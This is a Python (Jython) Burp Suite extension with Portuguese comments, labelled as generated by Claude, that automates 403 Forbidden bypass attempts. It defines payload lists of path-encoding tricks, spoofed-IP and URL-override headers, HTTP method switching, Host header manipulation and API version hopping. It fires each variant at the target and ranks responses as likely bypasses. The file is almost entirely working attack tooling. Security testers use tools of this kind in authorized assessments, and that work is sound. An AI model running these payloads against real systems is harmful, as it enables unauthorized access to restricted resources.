# =============================================================================
#  bypass403.py — Burp Suite Extension
#  Autor: gerado por Claude (Anthropic)
#  Compatibilidade: Burp Suite Pro/Community + Jython 2.7
#
#  Instalacao:
#    1. Extender > Options > Python Environment > selecione o Jython .jar
#    2. Extender > Extensions > Add > Type: Python > selecione este arquivo
#    3. Clique direito em qualquer request > Try 403 Bypass
# =============================================================================

from burp import IBurpExtender, IContextMenuFactory, ITab, IHttpRequestResponse
from javax.swing import (
    JPanel, JScrollPane, JTable, JButton, JLabel, JSplitPane,
    JFrame, SwingUtilities, BorderFactory, JTextArea, JTabbedPane,
    SwingConstants, UIManager, JProgressBar, Box, BoxLayout,
    JCheckBox, JComboBox, JSeparator, JToolBar
)
from javax.swing.table import DefaultTableModel, DefaultTableCellRenderer
from java.awt import (
    BorderLayout, Color, Font, Dimension, FlowLayout,
    GridBagLayout, GridBagConstraints, Insets, Cursor
)
from java.awt.event import ActionListener, MouseAdapter
from java.lang import Thread, Runnable, String
from java.util import ArrayList
import threading
import re


# =============================================================================
#  CONSTANTES DE BYPASS
# =============================================================================

PATH_PAYLOADS = [
    # Trailing chars
    ("trailing_slash",          "{path}/"),
    ("trailing_dot",            "{path}/."),
    ("trailing_semicolon",      "{path};/"),
    ("double_slash",            "//{path_no_slash}"),
    ("dot_slash",               "/./{path_no_slash}"),
    ("semicolon_slash",         "{path};/"),
    # URL encoding
    ("url_encoded_slash",       "{path}%2F"),
    ("url_encoded_dot",         "{path}%2e"),
    ("encoded_a",               "/{encoded_first}{path_rest}"),
    ("double_encoded",          "{path_double_encoded}"),
    ("null_byte",               "{path}%00"),
    ("tab_encoded",             "{path}%09"),
    ("space_encoded",           "{path}%20"),
    ("newline_encoded",         "{path}%0a"),
    # Case
    ("uppercase",               "{path_upper}"),
    # Dot tricks
    ("dot_dot_slash",           "{path}/..;/"),
    ("path_traversal",          "{path}/../{path_no_slash}"),
    # Wildcard tricks
    ("star_suffix",             "{path}*"),
    ("question_suffix",         "{path}?"),
    ("hash_suffix",             "{path}#"),
]

HEADER_PAYLOADS = [
    # IP Spoofing
    ("X-Forwarded-For",         "127.0.0.1"),
    ("X-Forwarded-For",         "localhost"),
    ("X-Forwarded-For",         "0.0.0.0"),
    ("X-Forwarded-For",         "::1"),
    ("X-Real-IP",               "127.0.0.1"),
    ("X-Client-IP",             "127.0.0.1"),
    ("X-Remote-IP",             "127.0.0.1"),
    ("X-Remote-Addr",           "127.0.0.1"),
    ("X-Host",                  "127.0.0.1"),
    ("X-Originating-IP",        "127.0.0.1"),
    ("True-Client-IP",          "127.0.0.1"),
    ("CF-Connecting-IP",        "127.0.0.1"),
    ("Forwarded",               "for=127.0.0.1"),
    ("X-ProxyUser-Ip",          "127.0.0.1"),
    ("Client-IP",               "127.0.0.1"),
    # Path override
    ("X-Original-URL",          "{path}"),
    ("X-Rewrite-URL",           "{path}"),
    ("X-Override-URL",          "{path}"),
    ("X-Forwarded-Path",        "{path}"),
    ("X-Custom-IP-Authorization","127.0.0.1"),
    # Internal flags
    ("X-Internal",              "true"),
    ("X-Internal-Request",      "1"),
    ("X-Forwarded-Host",        "localhost"),
    ("X-Forwarded-Host",        "127.0.0.1"),
    # Referer tricks
    ("Referer",                 "https://{host}{path}"),
    ("Referer",                 "https://{host}/"),
    ("Origin",                  "https://{host}"),
    ("Origin",                  "null"),
    # Content type tricks
    ("Content-Type",            "application/json"),
    ("Content-Type",            "application/x-www-form-urlencoded"),
]

METHOD_PAYLOADS = [
    "POST",
    "HEAD",
    "OPTIONS",
    "PUT",
    "DELETE",
    "TRACE",
    "PATCH",
    "CONNECT",
    "PROPFIND",
    "PROPPATCH",
]

PROTOCOL_PAYLOADS = [
    # HTTP version downgrade
    ("http_version",            "HTTP/1.0"),
    # Port in host
    ("port_80",                 "{host}:80"),
    ("port_443",                "{host}:443"),
    ("port_8080",               "{host}:8080"),
    ("port_8443",               "{host}:8443"),
    # Host manipulation
    ("host_localhost",          "localhost"),
    ("host_127",                "127.0.0.1"),
    ("host_localtest",          "localtest.me"),
]

API_VERSION_PATTERNS = [
    "v0", "v1", "v2", "v3", "beta", "alpha", "dev",
    "internal", "test", "legacy", "old",
]

# Combinacoes de headers multiplos (para bypass mais agressivo)
HEADER_COMBOS = [
    [("X-Forwarded-For", "127.0.0.1"), ("X-Original-URL", "{path}")],
    [("X-Forwarded-For", "127.0.0.1"), ("X-Real-IP", "127.0.0.1")],
    [("X-Forwarded-For", "127.0.0.1"), ("X-Internal", "true")],
    [("X-Forwarded-Host", "localhost"), ("X-Forwarded-For", "127.0.0.1")],
]


# =============================================================================
#  EXTENSAO PRINCIPAL
# =============================================================================

class BurpExtender(IBurpExtender, IContextMenuFactory, ITab):

    def registerExtenderCallbacks(self, callbacks):
        self._callbacks = callbacks
        self._helpers   = callbacks.getHelpers()

        callbacks.setExtensionName("403 Bypass Pro")
        callbacks.registerContextMenuFactory(self)

        # Constroi a UI na thread do Swing
        SwingUtilities.invokeLater(self._build_ui)

        print("[403 Bypass Pro] Extensao carregada.")
        print("[403 Bypass Pro] Clique direito em uma request > Try 403 Bypass")

    # -------------------------------------------------------------------------
    #  ITab
    # -------------------------------------------------------------------------
    def getTabCaption(self):
        return "403 Bypass"

    def getUiComponent(self):
        return self._main_panel

    # -------------------------------------------------------------------------
    #  IContextMenuFactory
    # -------------------------------------------------------------------------
    def createMenuItems(self, invocation):
        from javax.swing import JMenuItem
        menu_item = JMenuItem("Try 403 Bypass")

        class MenuListener(ActionListener):
            def __init__(self, ext, inv):
                self._ext = ext
                self._inv = inv
            def actionPerformed(self, event):
                messages = self._inv.getSelectedMessages()
                if messages:
                    self._ext._start_bypass(messages[0])

        menu_item.addActionListener(MenuListener(self, invocation))
        items = ArrayList()
        items.add(menu_item)
        return items

    # -------------------------------------------------------------------------
    #  UI
    # -------------------------------------------------------------------------
    def _build_ui(self):
        self._main_panel = JPanel(BorderLayout())
        self._main_panel.setBackground(Color(30, 30, 30))

        # --- Toolbar superior ---
        toolbar = JPanel(FlowLayout(FlowLayout.LEFT, 10, 8))
        toolbar.setBackground(Color(40, 40, 40))
        toolbar.setBorder(BorderFactory.createMatteBorder(0, 0, 1, 0, Color(80, 80, 80)))

        title_lbl = JLabel("  403 Bypass Pro")
        title_lbl.setFont(Font("Monospaced", Font.BOLD, 14))
        title_lbl.setForeground(Color(255, 140, 0))
        toolbar.add(title_lbl)

        sep = JSeparator(SwingConstants.VERTICAL)
        sep.setPreferredSize(Dimension(1, 24))
        sep.setForeground(Color(80, 80, 80))
        toolbar.add(sep)

        self._status_lbl = JLabel("Aguardando request...")
        self._status_lbl.setForeground(Color(180, 180, 180))
        self._status_lbl.setFont(Font("Monospaced", Font.PLAIN, 12))
        toolbar.add(self._status_lbl)

        self._progress_bar = JProgressBar()
        self._progress_bar.setPreferredSize(Dimension(200, 16))
        self._progress_bar.setStringPainted(True)
        self._progress_bar.setVisible(False)
        self._progress_bar.setForeground(Color(255, 140, 0))
        self._progress_bar.setBackground(Color(60, 60, 60))
        toolbar.add(self._progress_bar)

        btn_clear = JButton("Limpar")
        btn_clear.setBackground(Color(70, 70, 70))
        btn_clear.setForeground(Color(220, 220, 220))
        btn_clear.setFocusPainted(False)
        btn_clear.addActionListener(lambda e: self._clear_results())
        toolbar.add(btn_clear)

        # --- Tabela de resultados ---
        cols = ["#", "Tecnica", "Detalhe", "Metodo", "Status", "Tam. (bytes)", "Confianca"]
        self._table_model = DefaultTableModel(cols, 0)
        self._table_model.isCellEditable = lambda r, c: False

        self._table = JTable(self._table_model)
        self._table.setBackground(Color(35, 35, 35))
        self._table.setForeground(Color(220, 220, 220))
        self._table.setGridColor(Color(60, 60, 60))
        self._table.setSelectionBackground(Color(255, 140, 0, 80))
        self._table.setSelectionForeground(Color(255, 255, 255))
        self._table.setFont(Font("Monospaced", Font.PLAIN, 12))
        self._table.getTableHeader().setBackground(Color(50, 50, 50))
        self._table.getTableHeader().setForeground(Color(255, 140, 0))
        self._table.getTableHeader().setFont(Font("Monospaced", Font.BOLD, 12))
        self._table.setRowHeight(22)

        # Renderer colorido por status
        renderer = StatusColorRenderer()
        for i in range(len(cols)):
            self._table.getColumnModel().getColumn(i).setCellRenderer(renderer)

        # Ajusta larguras
        widths = [40, 160, 280, 70, 60, 110, 90]
        for i, w in enumerate(widths):
            self._table.getColumnModel().getColumn(i).setPreferredWidth(w)

        # Clique na linha -> mostra detalhes
        ext = self
        class RowClickListener(MouseAdapter):
            def mouseClicked(self, e):
                row = ext._table.getSelectedRow()
                if row >= 0:
                    ext._show_detail(row)
        self._table.addMouseListener(RowClickListener())

        table_scroll = JScrollPane(self._table)
        table_scroll.setBackground(Color(30, 30, 30))
        table_scroll.getViewport().setBackground(Color(35, 35, 35))
        table_scroll.setBorder(BorderFactory.createEmptyBorder())

        # --- Painel de detalhes ---
        self._detail_area = JTextArea()
        self._detail_area.setEditable(False)
        self._detail_area.setBackground(Color(25, 25, 25))
        self._detail_area.setForeground(Color(200, 255, 200))
        self._detail_area.setFont(Font("Monospaced", Font.PLAIN, 11))
        self._detail_area.setCaretColor(Color(255, 140, 0))

        detail_scroll = JScrollPane(self._detail_area)
        detail_scroll.setBorder(
            BorderFactory.createTitledBorder(
                BorderFactory.createLineBorder(Color(80, 80, 80)),
                "  Detalhes da Request/Response  ",
                0, 0,
                Font("Monospaced", Font.BOLD, 11),
                Color(255, 140, 0)
            )
        )
        detail_scroll.setPreferredSize(Dimension(0, 220))

        # Split pane
        split = JSplitPane(JSplitPane.VERTICAL_SPLIT, table_scroll, detail_scroll)
        split.setResizeWeight(0.65)
        split.setBackground(Color(30, 30, 30))
        split.setDividerColor(Color(80, 80, 80))

        # --- Rodape com estatisticas ---
        footer = JPanel(FlowLayout(FlowLayout.LEFT, 12, 4))
        footer.setBackground(Color(40, 40, 40))
        footer.setBorder(BorderFactory.createMatteBorder(1, 0, 0, 0, Color(80, 80, 80)))

        self._stat_total = JLabel("Total: 0")
        self._stat_bypass = JLabel("Bypass: 0")
        self._stat_redirect = JLabel("Redirect: 0")
        self._stat_other = JLabel("Outros: 0")

        for lbl, color in [
            (self._stat_total,    Color(180, 180, 180)),
            (self._stat_bypass,   Color(100, 255, 100)),
            (self._stat_redirect, Color(255, 200, 50)),
            (self._stat_other,    Color(150, 150, 150)),
        ]:
            lbl.setFont(Font("Monospaced", Font.BOLD, 11))
            lbl.setForeground(color)
            footer.add(lbl)

        self._main_panel.add(toolbar, BorderLayout.NORTH)
        self._main_panel.add(split, BorderLayout.CENTER)
        self._main_panel.add(footer, BorderLayout.SOUTH)

        # Registra a aba no Burp
        self._callbacks.addSuiteTab(self)

        # Armazena resultados para detalhes
        self._results = []

    # -------------------------------------------------------------------------
    #  Exibe detalhe da linha selecionada
    # -------------------------------------------------------------------------
    def _show_detail(self, row):
        if row < len(self._results):
            r = self._results[row]
            self._detail_area.setText(r.get("detail", ""))
            self._detail_area.setCaretPosition(0)

    # -------------------------------------------------------------------------
    #  Limpa resultados
    # -------------------------------------------------------------------------
    def _clear_results(self):
        self._table_model.setRowCount(0)
        self._results = []
        self._detail_area.setText("")
        self._update_stats()

    # -------------------------------------------------------------------------
    #  Inicia bypass em thread separada
    # -------------------------------------------------------------------------
    def _start_bypass(self, message):
        t = threading.Thread(target=self._run_bypass, args=(message,))
        t.daemon = True
        t.start()

    def _run_bypass(self, message):
        SwingUtilities.invokeLater(lambda: self._set_status("Analisando request...", True))

        req_info = self._helpers.analyzeRequest(message)
        headers  = list(req_info.getHeaders())
        body     = message.getRequest()[req_info.getBodyOffset():]

        method   = req_info.getMethod()
        url      = req_info.getUrl()
        path     = url.getPath()
        host     = url.getHost()
        port     = url.getPort()
        protocol = url.getProtocol()
        is_https = (protocol == "https")

        # Guarda o status original
        original_status = self._get_status(message)

        # Monta lista de todos os testes
        all_tests = []

        # --- 1. Path manipulation ---
        path_no_slash = path.lstrip("/")
        path_upper    = path.upper()
        path_double   = self._double_encode(path)

        # tenta encode do primeiro char
        if len(path_no_slash) > 0:
            first_char    = path_no_slash[0]
            encoded_first = "%%%02X" % ord(first_char)
            path_rest     = path_no_slash[1:]
        else:
            encoded_first = ""
            path_rest     = ""

        for name, tpl in PATH_PAYLOADS:
            try:
                new_path = tpl.format(
                    path             = path,
                    path_no_slash    = path_no_slash,
                    path_upper       = path_upper,
                    path_double_encoded = path_double,
                    encoded_first    = encoded_first,
                    path_rest        = path_rest,
                )
            except (KeyError, IndexError):
                continue
            all_tests.append({
                "category": "Path",
                "name":     name,
                "detail":   new_path,
                "mod":      ("path", new_path),
            })

        # --- 2. Header injection ---
        for hdr_name, hdr_val_tpl in HEADER_PAYLOADS:
            hdr_val = hdr_val_tpl.format(path=path, host=host)
            all_tests.append({
                "category": "Header",
                "name":     hdr_name,
                "detail":   "%s: %s" % (hdr_name, hdr_val),
                "mod":      ("header_add", hdr_name, hdr_val),
            })

        # --- 3. Method switching ---
        for m in METHOD_PAYLOADS:
            if m != method:
                all_tests.append({
                    "category": "Method",
                    "name":     m,
                    "detail":   "%s %s" % (m, path),
                    "mod":      ("method", m),
                })

        # --- 4. Protocol / Host ---
        for name, tpl in PROTOCOL_PAYLOADS:
            val = tpl.format(host=host, path=path)
            all_tests.append({
                "category": "Protocol",
                "name":     name,
                "detail":   val,
                "mod":      ("protocol", name, val),
            })

        # --- 5. API version hopping ---
        ver_match = re.search(r'/(v\d+|beta|alpha|dev|internal|test|legacy|old)/', path)
        if ver_match:
            cur_ver = ver_match.group(1)
            for v in API_VERSION_PATTERNS:
                if v != cur_ver:
                    new_path = path.replace("/" + cur_ver + "/", "/" + v + "/", 1)
                    all_tests.append({
                        "category": "API Version",
                        "name":     v,
                        "detail":   new_path,
                        "mod":      ("path", new_path),
                    })

        # --- 6. Header combos ---
        for i, combo in enumerate(HEADER_COMBOS):
            resolved = []
            for hk, hv_tpl in combo:
                hv = hv_tpl.format(path=path, host=host)
                resolved.append((hk, hv))
            all_tests.append({
                "category": "Header Combo",
                "name":     "combo_%d" % i,
                "detail":   " + ".join("%s: %s" % (k, v) for k, v in resolved),
                "mod":      ("header_combo", resolved),
            })

        total = len(all_tests)
        SwingUtilities.invokeLater(lambda: self._progress_bar.setMaximum(total))
        SwingUtilities.invokeLater(lambda: self._progress_bar.setValue(0))
        SwingUtilities.invokeLater(lambda: self._progress_bar.setVisible(True))

        counts = {"bypass": 0, "redirect": 0, "other": 0}

        for idx, test in enumerate(all_tests):
            SwingUtilities.invokeLater(
                lambda i=idx: (
                    self._progress_bar.setValue(i + 1),
                    self._set_status("Testando %d/%d..." % (i + 1, total), True)
                )
            )

            try:
                new_req, display_method = self._build_request(
                    headers, body, method, path, host, port, test
                )
                http_svc = self._callbacks.getHelpers().buildHttpService(
                    host, port if port != -1 else (443 if is_https else 80), is_https
                )
                resp = self._callbacks.makeHttpRequest(http_svc, new_req)
                status_code = self._get_status(resp)
                resp_len    = len(resp.getResponse()) if resp.getResponse() else 0

                confidence  = self._confidence(original_status, status_code)
                detail_txt  = self._format_detail(test, new_req, resp)

                row_idx = self._table_model.getRowCount()
                result = {
                    "detail": detail_txt,
                    "status": status_code,
                }
                self._results.append(result)

                # Conta estatisticas
                if status_code in (200, 201, 202):
                    counts["bypass"] += 1
                elif status_code in (301, 302, 303, 307, 308):
                    counts["redirect"] += 1
                else:
                    counts["other"] += 1

                row_data = [
                    row_idx + 1,
                    test["category"],
                    test["detail"][:60] + ("..." if len(test["detail"]) > 60 else ""),
                    display_method,
                    status_code,
                    resp_len,
                    confidence,
                ]
                final_counts = dict(counts)
                SwingUtilities.invokeLater(
                    lambda r=row_data, c=final_counts: (
                        self._table_model.addRow(r),
                        self._update_stats(c, total)
                    )
                )

            except Exception as e:
                self._results.append({"detail": "ERRO: %s" % str(e), "status": -1})
                row_idx = self._table_model.getRowCount()
                SwingUtilities.invokeLater(
                    lambda ri=row_idx: self._table_model.addRow(
                        [ri + 1, test["category"], test["detail"][:60], method, "ERR", 0, "N/A"]
                    )
                )

        SwingUtilities.invokeLater(lambda: self._progress_bar.setVisible(False))
        SwingUtilities.invokeLater(
            lambda: self._set_status(
                "Concluido! %d testes | %d bypass | %d redirect" % (
                    total, counts["bypass"], counts["redirect"]
                ),
                False
            )
        )

    # -------------------------------------------------------------------------
    #  Constroi nova request com modificacao
    # -------------------------------------------------------------------------
    def _build_request(self, orig_headers, body, method, path, host, port, test):
        mod = test["mod"]
        headers = list(orig_headers)
        cur_method = method
        cur_path   = path

        if mod[0] == "path":
            cur_path = mod[1]

        elif mod[0] == "method":
            cur_method = mod[1]

        elif mod[0] == "header_add":
            hdr_name, hdr_val = mod[1], mod[2]
            # Remove header existente com mesmo nome
            headers = [h for h in headers if not h.lower().startswith(hdr_name.lower() + ":")]
            headers.append("%s: %s" % (hdr_name, hdr_val))

        elif mod[0] == "header_combo":
            for hdr_name, hdr_val in mod[1]:
                headers = [h for h in headers if not h.lower().startswith(hdr_name.lower() + ":")]
                headers.append("%s: %s" % (hdr_name, hdr_val))

        elif mod[0] == "protocol":
            name = mod[1]
            val  = mod[2]
            if name == "http_version":
                # Downgrade — troca a request line
                pass  # handled below
            elif name.startswith("port_"):
                headers[0] = re.sub(r'^(\S+)\s+\S+\s+HTTP/', "%s %s HTTP/" % (cur_method, cur_path), headers[0])
                # Muda Host header
                headers = [h for h in headers if not h.lower().startswith("host:")]
                headers.append("Host: " + val)
            elif name.startswith("host_"):
                headers = [h for h in headers if not h.lower().startswith("host:")]
                headers.append("Host: " + val)

        # Monta request line
        if mod[0] == "protocol" and mod[1] == "http_version":
            req_line = "%s %s HTTP/1.0" % (cur_method, cur_path)
        else:
            req_line = "%s %s HTTP/1.1" % (cur_method, cur_path)

        headers[0] = req_line

        new_req = self._helpers.buildHttpMessage(headers, body)
        return new_req, cur_method

    # -------------------------------------------------------------------------
    #  Helpers
    # -------------------------------------------------------------------------
    def _get_status(self, message):
        try:
            resp = message.getResponse()
            if resp:
                info = self._helpers.analyzeResponse(resp)
                return info.getStatusCode()
        except:
            pass
        return 0

    def _confidence(self, original, current):
        if current in (200, 201, 202):
            return "HIGH  ✓"
        elif current in (301, 302, 307, 308):
            return "MED   ~"
        elif current == 500:
            return "LOW   ?"
        elif current == 403:
            return "FAIL  ✗"
        elif current == 404:
            return "FAIL  ✗"
        else:
            return "LOW   ?"

    def _double_encode(self, path):
        return path.replace("/", "%252F").replace(".", "%252E")

    def _format_detail(self, test, new_req, resp):
        lines = []
        lines.append("=" * 70)
        lines.append("TECNICA: %s — %s" % (test["category"], test["name"]))
        lines.append("DETALHE: %s" % test["detail"])
        lines.append("=" * 70)
        lines.append("")
        lines.append(">>> REQUEST ENVIADA:")
        lines.append("-" * 40)
        try:
            req_str = self._helpers.bytesToString(new_req)
            lines.append(req_str[:2000])
        except:
            lines.append("[erro ao decodificar request]")
        lines.append("")
        lines.append(">>> RESPONSE RECEBIDA:")
        lines.append("-" * 40)
        try:
            raw_resp = resp.getResponse()
            if raw_resp:
                resp_str = self._helpers.bytesToString(raw_resp)
                lines.append(resp_str[:3000])
            else:
                lines.append("[sem response]")
        except:
            lines.append("[erro ao decodificar response]")
        lines.append("=" * 70)
        return "\n".join(lines)

    def _set_status(self, msg, running):
        self._status_lbl.setText(msg)

    def _update_stats(self, counts=None, total=0):
        n = self._table_model.getRowCount()
        self._stat_total.setText("Total: %d" % n)
        if counts:
            self._stat_bypass.setText("Bypass: %d" % counts.get("bypass", 0))
            self._stat_redirect.setText("Redirect: %d" % counts.get("redirect", 0))
            self._stat_other.setText("Outros: %d" % counts.get("other", 0))


# =============================================================================
#  Renderer colorido por status HTTP
# =============================================================================
class StatusColorRenderer(DefaultTableCellRenderer):

    STATUS_COL = 4  # coluna "Status"

    def getTableCellRendererComponent(self, table, value, isSelected, hasFocus, row, col):
        c = DefaultTableCellRenderer.getTableCellRendererComponent(
            self, table, value, isSelected, hasFocus, row, col
        )
        if not isSelected:
            try:
                status_val = table.getModel().getValueAt(row, self.STATUS_COL)
                status = int(str(status_val))
                if status in (200, 201, 202):
                    c.setForeground(Color(80, 255, 120))
                    c.setBackground(Color(20, 60, 30))
                elif status in (301, 302, 303, 307, 308):
                    c.setForeground(Color(255, 200, 50))
                    c.setBackground(Color(60, 50, 20))
                elif status == 403:
                    c.setForeground(Color(255, 80, 80))
                    c.setBackground(Color(60, 20, 20))
                elif status == 404:
                    c.setForeground(Color(160, 80, 80))
                    c.setBackground(Color(40, 20, 20))
                elif status == 500:
                    c.setForeground(Color(200, 100, 255))
                    c.setBackground(Color(40, 20, 60))
                else:
                    c.setForeground(Color(180, 180, 180))
                    c.setBackground(Color(35, 35, 35))
            except:
                c.setForeground(Color(180, 180, 180))
                c.setBackground(Color(35, 35, 35))
        return c
